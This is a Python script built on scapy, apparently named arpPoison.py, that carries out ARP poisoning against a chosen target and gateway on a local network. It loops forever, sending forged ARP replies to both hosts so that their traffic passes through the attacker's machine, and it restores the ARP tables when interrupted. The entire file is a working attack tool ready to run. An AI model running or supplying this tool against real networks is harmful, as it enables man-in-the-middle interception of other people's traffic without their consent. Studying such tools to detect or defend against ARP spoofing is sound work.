import scapy.all as scapy
import sys
import time
import optparse
import os

def getUserInput():
    if os.geteuid() != 0:
        print("[-] Please run as root")
        sys.exit(1)
    parser = optparse.OptionParser("python3 arpPoison.py -r <range> ")
    parser.add_option(
        "-t", "--target", dest="target_ip", help="Target Ip"
    )
    parser.add_option(
        "-g", "--gateway", dest="gateway_ip", default="192.168.1.1", help="GateWay ip (default=192.168.1.1)"
    )
    parser.add_option(
        "-r", "--retry", dest="retry", default=4, help="Ip mac finder retry (default=4)"
    )
    (user_input, args) = parser.parse_args()
    if not user_input.target_ip:
        print("Invalid argument. Use -h for help.")
        sys.exit(1)
    return (user_input, args)


def findIpMac(ip):
    arp_req_pac = scapy.ARP(pdst=ip)
    brodcast_pac = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    combined_pac= brodcast_pac/arp_req_pac

    retry = 4
    if hasattr(getUserInput()[1], "retry") and getUserInput()[0].retry is not None:
        retry = getUserInput()[0].retry
    retryed = 0
    while retryed <= retry:
        answered = scapy.srp(combined_pac,timeout=2,retry=1,verbose=False)[0]
        if(len(answered) >= 1):
            break
        retryed+=1
    if retryed == retry or len(answered) == 0:
        print(f"\n[INFO] There is not found {ip} in net or not active")
        sys.exit(1)

    (snd,rcv) = answered[0]
    mac = rcv.hwsrc
    return mac


def arp_poisoning(target_ip, poisoned_ip,):
    target_mac = findIpMac(target_ip)
    arp_res = scapy.ARP(op=2,pdst=target_ip,hwdst=target_mac,psrc=poisoned_ip)
    # scapy.ls(scapy.ARP())
    scapy.send(arp_res,verbose=False,count=3)


def reset_poisoning(fooled_ip, gateway_ip,):
    fooled_mac = findIpMac(fooled_ip)
    gateway_mac = findIpMac(gateway_ip)
    arp_res = scapy.ARP(op=2,pdst=fooled_ip,hwdst=fooled_mac,psrc=gateway_ip,hwsrc=gateway_mac)
    # scapy.ls(scapy.ARP())
    scapy.send(arp_res,verbose=False,count=10)


def main():
    (user_input, args) = getUserInput()
    target_ip = user_input.target_ip
    gateway_ip = user_input.gateway_ip
    print("Started arp poisoning")
    num=0
    try:
        while True:
            arp_poisoning(target_ip, gateway_ip)
            arp_poisoning(gateway_ip, target_ip)
            num+=2
            print(f"\rSending Packets. {num} ",end="")
            time.sleep(2)
    except KeyboardInterrupt:
        reset_poisoning(target_ip, gateway_ip)
        reset_poisoning(gateway_ip, target_ip)
        print("\nQuit & Reset")


if __name__=="__main__":
    main()